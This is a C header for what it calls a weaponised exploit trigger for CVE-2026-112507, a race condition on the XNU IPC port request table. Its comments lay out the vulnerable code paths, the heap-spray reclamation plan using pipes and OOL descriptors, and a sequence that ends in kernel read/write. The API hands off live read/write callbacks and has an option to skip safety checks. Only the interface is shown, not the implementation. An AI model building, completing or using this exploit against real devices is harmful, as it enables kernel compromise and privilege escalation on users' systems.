/*
 * Trigger.h — CVE-2026-112507 weaponised trigger
 *
 * IPC port request-table stale-index race.
 * XNU ipc_port.c consumers do not revalidate the table pointer or
 * bounds after a concurrent resize.  Three vulnerable code paths:
 *
 *   free  — unchecked ldr/str, zeroes 16 bytes at stale slot
 *   mark  — add with no bounds, sets flag bits via RMW
 *   query — ldr with no check, reads from freed/reclaimed memory
 *
 * This module drives the race and sprays kalloc_data objects to
 * reclaim the freed table allocation.  When reclamation succeeds
 * the stale write corrupts a sprayed buffer; 27write's pipe chain
 * or our own R/W bootstrap takes it from there.
 *
 * Integration:
 *   trigger_init()           — one-time setup
 *   trigger_fire()           — run one race wave, report result
 *   trigger_establish_krw()  — full sequence: race → spray → R/W
 *   trigger_cleanup()        — tear down
 */

#ifndef TRIGGER_H
#define TRIGGER_H

#include <stdbool.h>
#include <stdint.h>
#include <stddef.h>

/* ── result codes ─────────────────────────────────────────────── */
enum {
    TRG_NONE        = 0,   /* no corruption detected             */
    TRG_PIPE_HIT    = 1,   /* pipe ring buffer corrupted         */
    TRG_OOL_HIT     = 2,   /* OOL descriptor corrupted           */
    TRG_LEAK        = 3,   /* kernel pointer leaked via query     */
    TRG_KRW         = 4,   /* full kernel R/W established         */
    TRG_PANIC_RISK  = -1,  /* stopped early — instability         */
    TRG_TIMEOUT     = -2,  /* deadline exceeded                   */
};

/* ── tuning knobs ─────────────────────────────────────────────── */
typedef struct {
    int     workers;       /* race threads        (default  6)    */
    int     depth;         /* ports per ring       (default 64)   */
    int     waves;         /* race iterations      (default 200)  */
    int     spray_pipes;   /* pipe spray count     (default 512)  */
    int     spray_size;    /* pipe buffer size     (default 1024) */
    int     ool_spray_n;   /* OOL descriptor spray (default 256)  */
    float   seconds;       /* wall-clock budget    (default 15.0) */
    bool    aggressive;    /* skip safety checks   (default false)*/
} trigger_cfg;

/* ── per-wave diagnostic ──────────────────────────────────────── */
typedef struct {
    int         result;             /* TRG_* code                 */
    int         waves_done;
    int         corruptions;        /* pipes with broken canary   */
    int         ool_corruptions;    /* OOL with broken canary     */
    uint64_t    leaked_ptr;         /* kernel pointer if TRG_LEAK */
    int         corrupted_pipe_idx; /* which pipe was hit         */
    int         corrupted_offset;   /* byte offset of corruption  */
    uint64_t    corrupted_value;    /* first 8 bytes of damage    */
    uint32_t    kern_errors[32];    /* unique kern_return_t codes */
    int         kern_error_count;
    char        log[8192];
} trigger_result;

/* ── API ──────────────────────────────────────────────────────── */

/* Defaults for the config struct. */
void trigger_defaults(trigger_cfg *cfg);

/* One-time init — allocates internal state. */
int  trigger_init(const trigger_cfg *cfg);

/* Run one full trigger sequence.
 * Returns: TRG_PIPE_HIT, TRG_OOL_HIT, TRG_LEAK, TRG_NONE, or negative. */
int  trigger_fire(trigger_result *res);

/* Convenience: fire until corruption, then bootstrap to kernel R/W.
 * On success (TRG_KRW) the read/write callbacks are live and can
 * be passed to eng_install_external(). */
int  trigger_establish_krw(
        bool (**kread)(uint64_t addr, void *buf, size_t len),
        bool (**kwrite)(uint64_t addr, const void *buf, size_t len));

/* Release everything. Safe to call even if init was never called. */
void trigger_cleanup(void);

/* Quick diagnostic: returns a human-readable summary of the last
 * trigger_result.  Valid until the next trigger_fire() call. */
const char *trigger_last_log(void);

#endif /* TRIGGER_H */
